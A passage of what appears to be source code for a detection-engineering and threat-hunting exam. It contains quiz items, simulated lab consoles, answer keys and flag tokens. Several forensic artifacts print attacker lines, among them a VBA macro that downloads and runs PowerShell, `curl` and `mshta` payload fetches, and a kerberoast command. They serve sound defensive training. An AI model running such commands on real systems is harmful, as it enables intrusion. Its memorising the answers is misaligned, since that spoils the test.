            "/home/det-eng/.bash_history":
              "ls /opt/sigma/rules/\n" +
              "cat /opt/sigma/rules/svc_install_v1.yml\n" +
              "cat /opt/sigma/events/svc-install.jsonl\n" +
              "sigma test",
          },
          commands: {
            "sigma test":
              "sigma bench v0.4 — usage: sigma test <rule.yml> <events.jsonl>\n" +
              "A rule PASSES when it matches every malicious event and zero benign\n" +
              "events from the labeled ground-truth file.\n" +
              "example: sigma test /opt/sigma/rules/svc_install_v1.yml /opt/sigma/events/svc-install.jsonl",
            "sigma test /opt/sigma/rules/svc_install_v1.yml":
              "[bench] rule:   svc_install_v1.yml\n" +
              "[bench] events: 6 loaded (2 malicious, 4 benign)\n" +
              "[bench] trace:  condition `selection and filter_benign` requires an event\n" +
              "                to ALSO satisfy the benign-name filter\n" +
              "[bench] FAIL — matched 0 malicious, 2 benign\n" +
              "hint: exclusion lists only exclude when negated (boolean algebra).",
            "sigma test /opt/sigma/rules/svc_install_v2.yml":
              "[bench] rule:   svc_install_v2.yml\n" +
              "[bench] events: 6 loaded (2 malicious, 4 benign)\n" +
              "[bench] trace:  selection keys on EventID 7040 — that is\n" +
              "                'service start type changed', not 'service installed'\n" +
              "[bench] FAIL — matched 0 malicious, 0 benign\n" +
              "hint: the wrong EventID keys the wrong stream entirely.",
            "sigma test /opt/sigma/rules/svc_install_v3.yml":
              "[bench] rule:   svc_install_v3.yml\n" +
              "[bench] events: 6 loaded (2 malicious, 4 benign)\n" +
              "[match] SysmonHelper   powershell.exe -nop -w hidden -enc ...\n" +
              "[match] W64Time        cmd.exe /c powershell -c IEX(iwr ...)\n" +
              "[bench] PASS — matched 2/2 malicious, 0/4 benign\n" +
              "[bench] deployment token: rtd{sigma_validated_not_filter}",
          },
        },
      },
      answer: {
        type: "input",
        accepted: ["rtd{sigma_validated_not_filter}"],
        explain:
          "v1's condition `selection and filter_benign` inverts the exclusion (it only matches the benign names); v2 keys on EID 7040 — start-type change — so it never sees installs; v3 uses `selection and not filter_benign` on 7045, matching both scripted-interpreter installs and none of the benign services. Reading the boolean algebra before deploying is the whole point of the bench: syntactically valid rules can be semantically dead.",
      },
    },
    // ---- Q16 emulation from CTI ----
    {
      idx: 16,
      type: "mcq",
      domain: "Adversary Emulation",
      points: 10,
      prompt:
        "You are scoping EMU-77, an emulation of the GREYHOUND cluster. Why anchor the technique list in the cluster's observed TTPs instead of sweeping the whole ATT&CK matrix?",
      options: [
        "Full-matrix sweeps violate ATT&CK's usage terms for commercial tooling.",
        "Emulation fidelity: time spent on techniques the actor never uses produces coverage numbers that never answer the only question that matters — 'would we catch THIS adversary' — and burns the exercise window before the high-value behaviors are even tested.",
        "The ATT&CK matrix only contains techniques documented within the last 12 months, so older TTPs can't be emulated.",
        "Observed TTPs are always the cheapest techniques to emulate, which keeps licensing costs down.",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "An emulation plan is a hypothesis test: 'our stack versus this adversary's observed behavior'. Anchoring every step in cited CTI (a sample, an incident write-up, a campaign report) keeps the exercise measurable and prioritized — the coverage gaps you find are gaps against a real threat model. A full-matrix sweep measures something, but it isn't threat-specific coverage, and the exercise window is finite.",
      },
    },
    // ---- Q17 kql index-friendly multi ----
    {
      idx: 17,
      type: "multi",
      domain: "Sigma & KQL Hunting",
      points: 10,
      prompt:
        "A fleet-wide hunt must run against hundreds of millions of rows. Select every construct that is generally index-friendly (fast) in KQL (select all that apply).",
      options: [
        "`where FileName has \"certutil\"`",
        "`where ProcessCommandLine contains \"-urlcache\"`",
        "`where ProcessId in (4012, 4013, 4014)`",
        "`where AccountName matches regex \"^svc_\"`",
        "`where InitiatingProcessFileName has_any (\"winword.exe\", \"excel.exe\", \"powerpnt.exe\")`",
      ],
      answer: {
        type: "multi",
        idxs: [0, 2, 4],
        explain:
          "has, has_any and in all resolve through Kusto's term indexes (token or value equality) and scale across billions of rows. contains is a substring scan of the raw column and matches regex is a full-scan pattern evaluation — both are legitimate tools but budget-busters at fleet scale, so you reserve them for narrow, pre-filtered result sets.",
      },
    },
    // ---- Q18 sysmon process access ----
    {
      idx: 18,
      type: "mcq",
      domain: "Telemetry & Logging",
      points: 10,
      prompt:
        "You must detect LSASS credential reading on a fleet that has NO EDR, only Sysmon and Windows auditing. Which Sysmon event do you configure, and what does it give you?",
      options: [
        "EID 7 — image loaded: fires when LSASS loads a suspicious DLL.",
        "EID 8 — create remote thread: covers cross-process injection only, not reads.",
        "EID 10 — ProcessAccess: the source image, the target image (lsass.exe) and the GrantedAccess mask (e.g. 0x1010 for read/dump-style rights) for every handle open — the raw material a T1003.001 detection is built from.",
        "EID 13 — registry set: only registry persistence by LSASS itself.",
      ],
      answer: {
        type: "mcq",
        idx: 2,
        explain:
          "Credential dumping starts with OpenProcess on lsass.exe, and Sysmon EID 10 records exactly that triple: who opened, what was opened, with which access mask. Mask 0x1010 (PROCESS_VM_READ | PROCESS_QUERY_INFORMATION) is the classic mimikatz-style read and a high-signal filter when combined with unusual source images. EID 7 sees module loads, EID 8 sees remote-thread creation — different attack mechanics entirely.",
      },
    },
    // ---- Q19 SCENARIO timeline dwell ----
    {
      idx: 19,
      type: "scenario",
      domain: "Digital Forensics",
      points: 20,
      prompt:
        "HANDS-ON — timeline analysis: compute the initial-compromise dwell window.",
      scenario: {
        brief:
          "You rebuilt a super-timeline for WKS-4412 after confirming a phishing delivery. The excerpt below merges prefetch, registry, file-system and event-log sources (TLN-style: date | time | TZ | source | description).",
        artifacts: [
          {
            name: "timeline excerpt (TLN)",
            body:
              "2025-03-10|16:22:10|UTC|PREF|EXCEL.EXE-7C11A08D.pf — execution #4 (benign, prior-day usage)\n" +
              "2025-03-11|08:41:03|UTC|FILE|Users/j.mertens/Downloads/Invoice_9932.xlsm — $SI Created\n" +
              "2025-03-11|08:42:57|UTC|PREF|EXCEL.EXE-7C11A08D.pf — execution #5 (first EXCEL run after the file landed)\n" +
              "2025-03-11|08:43:12|UTC|REG|HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\OneDriveSync written: mshta.exe http://10.44.19.7/oad\n" +
              "2025-03-11|08:44:40|UTC|EVT|System 7045 — service 'MetricsAgent' installed, ImagePath C:\\ProgramData\\metrics\\upd.exe\n" +
              "2025-03-11|08:47:02|UTC|PREF|MSHTA.EXE-A1B2C3D4.pf — execution #1 (first ever)\n" +
              "2025-03-11|08:48:57|UTC|EVT|Security 4688 — process create: upd.exe --c2 10.44.19.7:8443\n" +
              "2025-03-11|08:52:20|UTC|PREF|UPD.EXE-33D1F7AA.pf — execution #2",
          },
        ],
        task:
          "How many minutes elapsed between the malicious document being opened (the first EXCEL execution after the .xlsm landed) and the beacon's first process-creation event (upd.exe)? Answer in whole minutes.",
        format: "A number of minutes, e.g. 42",
      },
      answer: {
        type: "input",
        accepted: ["6", "6 minutes", "six"],
        explain:
          "The maldoc landed at 08:41:03, and the first EXCEL execution after that is the 08:42:57 prefetch run (execution #5 — the prior #4 was the day before, a classic prefetch-timeframe trap). The beacon process-creation event for upd.exe is 08:48:57. 08:48:57 − 08:42:57 = exactly 6 minutes from user execution to C2 — the dwell window the report must state, derived by joining prefetch run counts with event-log timestamps.",
      },
    },
    // ---- Q20 purple loop retest ----
    {
      idx: 20,
      type: "mcq",
      domain: "Purple Team Operations",
      points: 10,
      prompt:
        "Last week a detection rule flooded false positives; a tuning change eliminated 98% of them. What MUST happen before 'coverage restored' can honestly be claimed?",
      options: [
        "Nothing — a lower false-positive rate is by definition better coverage.",
        "A peer review of the exclusion list is sufficient.",
        "The rule's severity should be raised to compensate for its quieter behavior.",
        "Replay the golden event sets (known-bad must still fire, known-benign must stay silent) and re-run the relevant atomic tests — tuning can silently exclude true positives, so the technique must be re-validated end-to-end before the coverage claim goes in the books.",
      ],
      answer: {
        type: "mcq",
        idx: 3,
        explain:
          "Every exclusion is a potential blind spot, and the only way to know a filter didn't swallow the attack pattern is to re-execute it: golden-event replay in CI catches logic regressions, and re-running the atomic test proves the live pipeline still carries the signal from sensor to alert. This re-test step is what separates a purple loop from a red-team report that blue files away — without it, every tuning change silently regresses coverage.",
      },
    },
    // ---- Q21 kql =~ ----
    {
      idx: 21,
      type: "mcq",
      domain: "Sigma & KQL Hunting",
      points: 10,
      prompt:
        "This hunt missed an event whose FileName was logged as \"WMIC.exe\":\n\n" +
        "    DeviceProcessEvents\n" +
        "    | where FileName == \"wmic.exe\" and ProcessCommandLine has \"call create\"\n\n" +
        "Which fix is correct?",
      options: [
        "Use the case-insensitive equality operator: `where FileName =~ \"wmic.exe\"` — plain `==` in KQL is case-sensitive, and Windows components log file names with inconsistent casing.",
        "Replace == with contains — contains is the case-insensitive form of equality.",
        "Write ==~ — the tilde always goes on the right side of the operator in KQL.",
        "Requote the value in single quotes — double quotes make == case-sensitive.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "KQL equality `==` is case-sensitive; `=~` is its case-insensitive sibling (and `!~` the negation). contains is indeed case-insensitive, but it is a substring operator — `contains \"wmic.exe\"` would also match \"mywmic.exe.docx\" — so it changes the semantics rather than fixing the case problem. There is no `==~` operator, and quote style has no effect on case sensitivity.",
      },
    },
    // ---- Q22 SCENARIO vba chr decode ----
    {
      idx: 22,
      type: "scenario",
      domain: "Malware Analysis",
      points: 20,
      prompt:
        "HANDS-ON — static macro triage: reconstruct the download target.",
      scenario: {
        brief:
          "The mail gateway quarantined an invoice workbook. VBA stomping removed the source, but the compiled macro decompiler recovered this fragment from the vbaProject stream.",
        artifacts: [
          {
            name: "recovered VBA fragment",
            body:
              "Sub AutoOpen()\n" +
              "    Dim s As String\n" +
              "    s = \"http://10.\" & Chr(50) & \"03.55.\" & Chr(57) & \"/gate\"\n" +
              "    Shell \"powershell -nop -w hidden -c \" & _\n" +
              "        \"IEX((New-Object Net.WebClient).DownloadString('\" & s & \"'))\", 0\n" +
              "End Sub",
          },
          {
            name: "analyst note",
            body:
              "ASCII quick reference: Chr(48)=\"0\" Chr(49)=\"1\" Chr(50)=\"2\" ... Chr(57)=\"9\"\n" +
              "The two Chr() calls hide two digits of the server address from naive string scanning.",
          },
        ],
        task:
          "Reconstruct the exact URL the macro passes to DownloadString and submit it.",
        format: "The full URL, e.g. http://10.0.0.1/stage",
      },
      answer: {
        type: "input",
        accepted: ["http://10.203.55.9/gate", "10.203.55.9/gate"],
        explain:
          "Chr(50) is \"2\" and Chr(57) is \"9\", so the concatenation yields http://10.203.55.9/gate — the second-stage loader location. The Chr() obfuscation exists purely to defeat string-based IOC scanning of macro bodies (and often gateway rules), which is why detection work on macro threats keys on behavioral artifacts — the Office-parent PowerShell spawn — rather than the literal URL. Manual reconstruction is the triage answer; YARA/Sigma handle it at scale with regex over Chr patterns.",
      },
    },
    // ---- Q23 wmic process call create ----
    {
      idx: 23,
      type: "mcq",
      domain: "MITRE ATT&CK Mapping",
      points: 10,
      prompt:
        "Fleet telemetry shows a workstation running:\n\n" +
        "    wmic.exe /node:10.10.20.14 process call create \"powershell -enc ...\"\n\n" +
        "Which ATT&CK technique covers this execution vector?",
      options: [
        "T1059.003 — Command and Scripting Interpreter: Windows Command Shell",
        "T1047 — Windows Management Instrumentation",
        "T1218.011 — Signed Binary Proxy Execution: Rundll32",
        "T1021.006 — Remote Services: Windows Remote Management",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "wmic.exe process call create over /node: is WMI remote execution — T1047. The PowerShell child it launches is a separate T1059.001 step (chain both in the detection), T1218.011 is rundll32 proxy execution, and WinRM-based lateral movement would be T1021.006 with different tooling entirely. WMI's dual role (benign admin workhorse and lateral-execution vehicle) is why the detection usually pivots on the /node: argument plus the spawned child rather than on wmic.exe alone.",
      },
    },
    // ---- Q24 sysmon dns query ----
    {
      idx: 24,
      type: "mcq",
      domain: "Telemetry & Logging",
      points: 10,
      prompt:
        "During an investigation you need which domain a process TRIED to resolve — including lookups that returned NXDOMAIN and never produced a connection — with the requesting process attached. Which telemetry gives you that?",
      options: [
        "Sysmon EID 3 — network connection events: they carry remote IPs but not the queried names.",
        "Windows Firewall pfirewall.log: it records only allowed/dropped IP sessions.",
        "Sysmon EID 22 — DNS query events: QueryName, QueryResults and the requesting Image, emitted whether or not any connection ever completes.",
        "Windows Security EID 5156 — filtering platform connection: IP tuples only.",
      ],
      answer: {
        type: "mcq",
        idx: 2,
        explain:
          "EID 22 logs the query itself at the client, before any connection exists — which is why it catches DGA domains, typo-squats and sinkholed C2 lookups that never become sessions. EID 3 and 5156 only see successful connections (IP tuples), and the firewall log is even coarser. For DNS-tunneling and pre-connection hunting, EID 22 plus DNS server-side logs is the standard pairing.",
      },
    },
    // ---- Q25 PRACTICAL kql pivot + intel host ----
    {
      idx: 25,
      type: "practical",
      domain: "Sigma & KQL Hunting",
      points: 30,
      prompt: "IN-CONSOLE LAB — advanced-hunting export pivot into the threat-intel repo.",
      brief:
        "An MDE advanced-hunting export for WKS-2201 is mirrored on your hunt box as a flat table. You know a spreadsheet macro kicked off the chain, but not which C2 endpoint the final stage uses. The CTI desk keeps its infrastructure-to-campaign index on a separate intel host reachable over SSH.",
      task:
        "Pivot through the DeviceProcessEvents export to identify the C2 endpoint the delivery chain reached, then look that infrastructure up on the intel host and submit the tracking token from the matching campaign entry.",
      format: "rtd{snake_case_words}",
      practical: {
        brief:
          "An MDE advanced-hunting export for WKS-2201 is mirrored on your hunt box as a flat table. You know a spreadsheet macro kicked off the chain, but not which C2 endpoint the final stage uses. The CTI desk keeps its infrastructure-to-campaign index on a separate intel host reachable over SSH.",
        task:
          "Pivot through the DeviceProcessEvents export to identify the C2 endpoint the delivery chain reached, then look that infrastructure up on the intel host and submit the tracking token from the matching campaign entry.",
        format: "rtd{snake_case_words}",
        env: {
          host: "mde-hunt",
          user: "hunter",
          os: "Ubuntu 22.04 (offline MDE hunting mirror)",
          motd: "mde-hunt — advanced-hunting exports mirrored for offline pivoting",
          files: {
            "/home/hunter/README.md":
              "# Hunt: WKS-2201 delivery chain (case NW-2201)\n" +
              "\n" +
              "The advanced-hunting export for WKS-2201 is mirrored at\n" +
              "/opt/hunt/DeviceProcessEvents.tsv (tab-separated).\n" +
              "\n" +
              "Known: an invoice macro started the chain. Unknown: which C2 endpoint\n" +
              "the final stage uses. Follow the parent-child chain across the export\n" +
              "and note the final stage's server argument.\n" +
              "\n" +
              "Infrastructure attribution lives with the CTI desk on intel-02:\n" +
              "    ssh intel@intel-02\n" +
              "Their repo is indexed by infrastructure hostname — grep the campaign\n" +
              "index for the endpoint you find, then read the campaign file.\n" +
              "The campaign entry carries a tracking token: that token is your flag.",
            "/opt/hunt/DeviceProcessEvents.tsv":
              "Timestamp\tFileName\tProcessCommandLine\tInitiatingProcessFileName\tAccountName\n" +
              "2025-03-11T08:39:12Z\tEXCEL.EXE\t\"EXCEL.EXE\" /n invoice_2201.xlsm\texplorer.exe\ta.hoffmann\n" +
              "2025-03-11T08:42:31Z\twscript.exe\t\"wscript.exe\" C:\\Users\\a.hoffmann\\AppData\\Local\\Temp\\inv_2201.js\tEXCEL.EXE\ta.hoffmann\n" +
              "2025-03-11T08:42:32Z\tconhost.exe\t\"conhost.exe\" 0x4\twscript.exe\ta.hoffmann\n" +
              "2025-03-11T08:42:47Z\tcmd.exe\tcmd /c curl -s -o C:\\ProgramData\\up2.exe http://10.203.44.9/up2.exe\twscript.exe\ta.hoffmann\n" +
              "2025-03-11T08:43:02Z\tup2.exe\t\"up2.exe\" --install --quiet\tcmd.exe\ta.hoffmann\n" +
              "2025-03-11T08:43:20Z\tup2.exe\t\"up2.exe\" --checkin --srv static-cdn.nordwind-logistics.example --p 443\tup2.exe\ta.hoffmann\n" +
              "2025-03-11T08:44:02Z\tchrome.exe\t\"chrome.exe\" https://logistics-portal.nordwind.example\texplorer.exe\ta.hoffmann\n" +
              "2025-03-11T08:44:31Z\tTeams.exe\t\"Teams.exe\" --type=renderer\tTeams.exe\ta.hoffmann\n" +
              "2025-03-11T08:45:10Z\tOneDrive.exe\t\"OneDrive.exe\" /background\texplorer.exe\ta.hoffmann\n" +
              "2025-03-11T08:45:44Z\trundll32.exe\t\"rundll32.exe\" C:\\WINDOWS\\system32\\dui70.dll,DllGetVersion\texplorer.exe\ta.hoffmann",
            "/home/hunter/.bash_history":
              "cat /opt/hunt/DeviceProcessEvents.tsv\n" +
              "grep -i up2 /opt/hunt/DeviceProcessEvents.tsv\n" +
              "ssh intel@intel-02",
            "/opt/hunt/DeviceNetworkEvents.tsv":
              "Timestamp        RemoteIP        RemoteUrl       InitiatingProcessFileName\n" +
              "2025-03-11T08:43:05Z     10.203.44.9     http://10.203.44.9/up2.exe      cmd.exe\n" +
              "2025-03-11T08:43:22Z     185.62.57.14    https://static-cdn.nordwind-logistics.example/gate\tup2.exe\n" +
              "2025-03-11T08:43:41Z     185.62.57.14    https://static-cdn.nordwind-logistics.example/gate\tup2.exe\n" +
              "2025-03-11T08:44:02Z     10.10.5.30      https://logistics-portal.nordwind.example       chrome.exe",
            "/home/hunter/hunt-todo.md":
              "# open hunts (update as you go)\n" +
              "- [x] NW-2207: credential dump via LSASS access — closed, handed to IR\n" +
              "- [ ] NW-2201: delivery-chain pivot — in progress (this box)\n" +
              "- [ ] NW-2214: suspicious scheduled task on WKS-2214 — queued\n" +
              "Rule of the desk: correlate the process table against the network\n" +
              "export before pinging the CTI desk — they charge back wasted cycles.",
          },
          systems: [
            {
              host: "intel-02",
              user: "intel",
              os: "Ubuntu 22.04 (CTI repo host)",
              motd: "intel-02 — threat intel repository (read-only)",
              files: {
                "/home/intel/README.txt":
                  "CTI repository layout:\n" +
                  "  campaigns/infrastructure-index.md  — hostname -> campaign quick index\n" +
                  "  campaigns/<name>.md                — per-campaign detail files\n" +
                  "Report sightings back to the CTI desk with the campaign's\n" +
                  "tracking_token so they can correlate across customers.",
                "/home/intel/campaigns/infrastructure-index.md":
                  "# infrastructure index (updated 2025-03-09)\n" +
                  "# grep by hostname; each row names the owning campaign file\n" +
                  "cdn-cache.nordwind-cdn.example         | NORDWIND-OPS (benign, owner: marketing)\n" +
                  "static-cdn.nordwind-logistics.example | SILVERTALON — actor-controlled, first seen 2025-02-27\n" +
                  "mail-relay.nordwind.example            | corporate mail relay (benign)\n" +
                  "metrics-rpt.example-cdn.test           | LOWTIDE — actor-controlled (fallback infra)\n" +
                  "logistics-portal.nordwind.example      | corporate intranet (benign)",
                "/home/intel/campaigns/silvertalon.md":
                  "# Campaign SILVERTALON\n" +
                  "status: active\n" +
                  "cluster: GREYHOUND-adjacent logistics targeting\n" +
                  "infrastructure:\n" +
                  "  static-cdn.nordwind-logistics.example — primary check-in, TCP/443\n" +
                  "  metrics-rpt.example-cdn.test — fallback\n" +
                  "tracking_token: rtd{kql_pivot_c2_chain}\n" +
                  "notes: token is required when reporting sightings back to the CTI desk.",
                "/home/intel/campaigns/lowtide.md":
                  "# Campaign LOWTIDE\n" +
                  "status: dormant since 2024-11\n" +
                  "infrastructure: metrics-rpt.example-cdn.test\n" +
                  "tracking_token: rtd{lowtide_dormant_marker}\n" +
                  "notes: do not confuse with SILVERTALON staging infrastructure.",
              },
            },
          ],
        },
      },
      answer: {
        type: "input",
        accepted: ["rtd{kql_pivot_c2_chain}"],
        explain:
          "Following the InitiatingProcessFileName column left to right reconstructs the chain: EXCEL.EXE → wscript.exe (inv_2201.js) → cmd.exe (curl download) → up2.exe, whose final check-in names the C2 server: static-cdn.nordwind-logistics.example. On intel-02 the infrastructure index maps that hostname to SILVERTALON, and the campaign file carries the tracking token. The LOWTIDE entry is the near-miss — a different campaign with different infrastructure.",
      },
    },
    // ---- Q26 hunting maturity model ----
    {
      idx: 26,
      type: "mcq",
      domain: "Threat Hunting Methodology",
      points: 10,
      prompt:
        "Your hunt team routinely converts published adversary procedures into scheduled, automated hunts that run fleet-wide — and also authors novel hunt procedures from its own telemetry research, feeding improvements back into collection strategy. Per David Bianco's Hunting Maturity Model, which level is this?",
      options: [
        "HMM1 — minimal: isolated hunts run by interested individuals when time allows.",
        "HMM2 — procedural: regularly scheduled intel-driven hunts, but nothing home-grown.",
        "HMM0 — initial: no intentional hunting at all.",
        "HMM4 — leading: hunts are automated into the environment and the team innovates new procedures from internal data, creating a feedback loop into collection and detection architecture.",
      ],
      answer: {
        type: "mcq",
        idx: 3,
        explain:
          "Both halves matter: automation of intel-driven hunts (the difference between HMM2 and HMM4) AND original procedure development from internal data (the HMM3 innovation trait). An HMM2 team only follows other people's playbooks; HMM3 innovates but doesn't industrialize. Knowing your HMM level tells you which investment moves you up a rung — usually data quality first, automation second.",
      },
    },
    // ---- Q27 execution artifacts multi ----
    {
      idx: 27,
      type: "multi",
      domain: "Digital Forensics",
      points: 10,
      prompt:
        "On a Windows 10 endpoint you must prove a suspicious binary EXECUTED (not merely existed). Select every artifact that evidences execution (select all that apply).",
      options: [
        "$MFT record for the binary — file creation and modification timestamps",
        "Prefetch — run counts, last execution times, volumes and loaded modules",
        "ShellBags — folder view preferences in the registry hive",
        "UserAssist — GUI applications launched via Explorer, with run counts (ROT13-encoded key names)",
        "Amcache — application inventory entries with SHA1 hashes and first-run timestamps",
      ],
      answer: {
        type: "multi",
        idxs: [1, 3, 4],
        explain:
          "Prefetch, UserAssist and Amcache all record execution. $MFT and ShellBags only prove existence or folder interaction. The classic exam trap reverses this pairing with ShimCache: AppCompatCache also records only file existence/path (plus last-modified), so a clean ShimCache hit is a lead, not proof — check Prefetch or Amcache before writing 'executed' in a report.",
      },
    },
    // ---- Q28 packed PE analysis ----
    {
      idx: 28,
      type: "mcq",
      domain: "Malware Analysis",
      points: 10,
      prompt:
        "Static triage of a suspicious sample:\n\n" +
        "    Sections:\n" +
        "      .text   entropy 7.31  R-X   raw size 0x2A000\n" +
        "      UPX0    entropy 0.00  RWX   raw size 0x0\n" +
        "      UPX1    entropy 7.89  R-X\n" +
        "      .idata  entropy 4.02  R--\n" +
        "    Imports: 3 functions total (LoadLibraryA, GetProcAddress, VirtualProtect)\n\n" +
        "What is the correct conclusion?",
      options: [
        "The sample is packed — a near-empty RWX section, a high-entropy compressed section and a decayed import table (only resolver-level imports) mean static strings and import-based rules are unreliable until it is unpacked in memory.",
        "It is a .NET assembly — UPX0 is the CLR header section.",
        "The low .idata entropy proves the import table was tampered with to hide APIs.",
        "RWX section flags are the default for modern MSVC-compiled binaries.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "That section layout is textbook UPX: UPX0 is the unpacking destination (empty on disk, RWX), UPX1 holds the compressed original image, and the three-import table is the runtime-resolver stub that rebuilds the real imports at execution. Practical consequences: hash and string-based detections will miss variants, so detonate and dump memory to recover the unpacked image (or run it under a tracing sandbox) before writing YARA rules.",
      },
    },
    // ---- Q29 SCENARIO kerberoast chain mapping ----
    {
      idx: 29,
      type: "scenario",
      domain: "MITRE ATT&CK Mapping",
      points: 20,
      prompt:
        "HANDS-ON — map the observed chain to the correct ATT&CK sub-technique ID.",
      scenario: {
        brief:
          "Sysmon telemetry from a monitored workstation captured a three-step chain minutes after a phishing document was opened. You must tag the credential-access step precisely for the coverage matrix.",
        artifacts: [
          {
            name: "Sysmon excerpt (WKS-1187)",
            body:
              "EID 1  08:51:03  ParentImage: WINWORD.EXE\n" +
              "         Image: C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe\n" +
              "         CommandLine: powershell.exe -nop -w hidden -enc SQBFAFgAKA...\n" +
              "\n" +
              "EID 1  08:51:40  ParentImage: powershell.exe\n" +
              "         Image: C:\\Temp\\rb.exe\n" +
              "         CommandLine: rb.exe kerberoast /nowrap /domain:nordwind.example\n" +
              "\n" +
              "EID 13 08:52:11  Image: rb.exe\n" +
              "         TargetObject: HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\OneDriveSync\n" +
              "         Details: mshta.exe http://10.44.19.7/oad",
          },
        ],
        task:
          "Submit the ATT&CK sub-technique ID (with dot suffix) for the credential-access action in this chain.",
        format: "A technique ID like T1234.001",
      },
      answer: {
        type: "input",
        accepted: ["T1558.003", "t1558.003"],
        explain:
          "A tool requesting Kerberos TGS tickets for SPN-backed accounts and emitting them crackable-offline (/nowrap, no hash wrapper) is Kerberoasting — T1558.003 under Steal or Forge Kerberos Tickets, Credential Access. The other chain steps map separately: the encoded PowerShell is T1059.001 and the Run-key write is T1547.001. Coverage matrices live and die on this precision — tagging the whole chain 'PowerShell' would hide a credential-access gap.",
      },
    },
    // ---- Q30 CI golden events ----
    {
      idx: 30,
      type: "mcq",
      domain: "Detection Engineering",
      points: 10,
      prompt:
        "Your detection rules live in Git with a CI pipeline. A field-mapping change lands in the SIEM schema (EventID becomes event.code). Which CI check catches a rule that still deploys fine but silently stops matching?",
      options: [
        "A YAML linter over the rule catalog — syntax errors are the top regression source.",
        "Golden-event replay: a versioned corpus of known-malicious events (must fire) and known-benign events (must stay silent) run against every rule change and every schema change — a semantic regression surfaces as a failing test, not as a missed intrusion.",
        "A spell-check pass over rule titles and descriptions to keep the catalog professional.",
        "pySigma conversion to every backend — if the rule still converts, its semantics are preserved.",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "Conversion success proves syntax and backend compatibility, not that the rule still matches events — a renamed field converts perfectly and matches nothing. Golden-event replay is the detection-engineering equivalent of unit tests: the corpus encodes intent (these bad events fire, these benign stay quiet), and any change to rules, pipelines or schema that breaks intent fails the build. Linting and spell-check catch cosmetics.",
      },
    },
    // ---- Q31 malfind interpretation ----
    {
      idx: 31,
      type: "mcq",
      domain: "Memory Forensics",
      points: 10,
      prompt:
        "Volatility 3 malfind output from a memory image:\n\n" +
        "    PID 4012  updchk.exe  Addr 0x1a0000  PAGE_EXECUTE_READWRITE  PrivateMemory: True\n" +
        "      4d 5a 90 00 03 00 00 00 04 00 00 00 ff ff 00 00   MZ..............\n\n" +
        "What does this region most likely contain, and why was it flagged?",
      options: [
        "A legitimately memory-mapped DLL — the MZ header proves a file-backed mapping.",
        "Heap fragmentation artifacts — RWX is common on large application heaps.",
        "Injected executable code: a private, writable-and-executable region that no file backs, carrying a complete PE header — mapped images are not MEM_PRIVATE with RWX, so malfind marks it for extraction.",
        "The process's main image — every process main module shows RWX protection.",
      ],
      answer: {
        type: "mcq",
        idx: 2,
        explain:
          "malfind flags VADs whose protection is executable and whose memory doesn't correspond to a mapped file — the signature of shellcode or an injected PE. A real DLL mapping would be MEM_MAPPED/IMAGE with file-backed data and RX (not RWX) protection, the main image lives at its own base with copy-on-write, and heaps are RW, not RWX. Next step: dump the region (malfind/vad dump) and treat it as an artifact for static analysis.",
      },
    },
    // ---- Q32 atomic vs caldera ----
    {
      idx: 32,
      type: "mcq",
      domain: "Adversary Emulation",
      points: 10,
      prompt:
        "You are picking tooling for a two-week purple program: week one validates individual detections, week two runs a chained adversary campaign. What is the correct division of labor between Atomic Red Team and MITRE CALDERA?",
      options: [
        "Atomic Red Team automates full intrusion chains; CALDERA runs single isolated tests.",
        "They are the same project under two names maintained by MITRE.",
        "CALDERA only works against Linux targets, so Windows coverage requires Atomic Red Team.",
        "Atomic Red Team is a library of small, ATT&CK-keyed single-technique tests (atomics) ideal for week-one detection validation; CALDERA is an automated adversary-emulation platform with agents and chained adversary profiles for week-two multi-step campaigns.",
      ],
      answer: {
        type: "mcq",
        idx: 3,
        explain:
          "The tools answer different questions. Atomics prove 'when technique X executes, does my rule fire?' — controlled, attributable, CI-friendly. CALDERA runs a fact-linked chain (initial access → discovery → collection → exfil) through an agent, answering 'does my pipeline correlate the steps of a campaign?' Both are open source; using each for its designed purpose is what makes the two-week program coherent.",
      },
    },
    // ---- Q33 4688 command line GPO ----
    {
      idx: 33,
      type: "mcq",
      domain: "Telemetry & Logging",
      points: 10,
      prompt:
        "Windows Security 4688 (process creation) events flow from every host, but the CommandLine field is empty across the entire fleet. What is missing?",
      options: [
        "The 'Include command line in process creation events' administrative-template policy — the 'Audit Process Creation' subcategory produces the 4688 event, but the command line is only embedded when this separate GPO setting is also enabled.",
        "Sysmon — without Sysmon installed, 4688 can never contain command lines.",
        "Nothing — 4688 only contains command lines on domain controllers.",
        "The firewall is stripping event fields in transit to the collector.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Two independent switches are at play: the audit subcategory turns on 4688, and the GPO under Computer Configuration > Administrative Templates > System > Audit Process Creation adds the command line to each event. Deploying one without the other is the single most common 'why is my command-line hunting blind' ticket — and the fix is a policy, not a sensor. Sysmon EID 1 is the alternative pipeline that carries command lines by design.",
      },
    },
    // ---- Q34 usn journal value ----
    {
      idx: 34,
      type: "mcq",
      domain: "Digital Forensics",
      points: 10,
      prompt:
        "What does the NTFS USN Change Journal give an investigator that the $MFT alone does not?",
      options: [
        "File content — the journal stores copies of small resident files.",
        "A near-real-time, append-only sequence of file operations (create, rename old/new name, delete, data extend) with sequence numbers — including deleted files whose $MFT records were later overwritten.",
        "Nothing — the journal duplicates $MFT timestamps in a different layout.",
        "Registry shell activity associated with each file operation.",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "$UsnJrnl:$J is an append-only operation log: it captures the operation type, file name and reference numbers in sequence, which lets you reconstruct rename chains and deletion order even after $MFT records get reused. $MFT is current-state (with limited history via $FN), so a deleted-and-overwritten file can vanish from it entirely while its create/rename/delete trail survives in the journal. Content is never stored there.",
      },
    },
    // ---- Q35 PRACTICAL persistence hunt ----
    {
      idx: 35,
      type: "practical",
      domain: "Threat Hunting Methodology",
      points: 30,
      prompt: "IN-CONSOLE LAB — persistence sweep across a Linux server and a Windows artifact collector.",
      brief:
        "Two hosts are in scope for a persistence sweep: this Linux app server (cron and systemd) and Windows endpoint WKS-1187, whose exported registry hives were pushed to the artifact collector. You are on the Linux server as the hunter; the collector is reachable over SSH.",
      task:
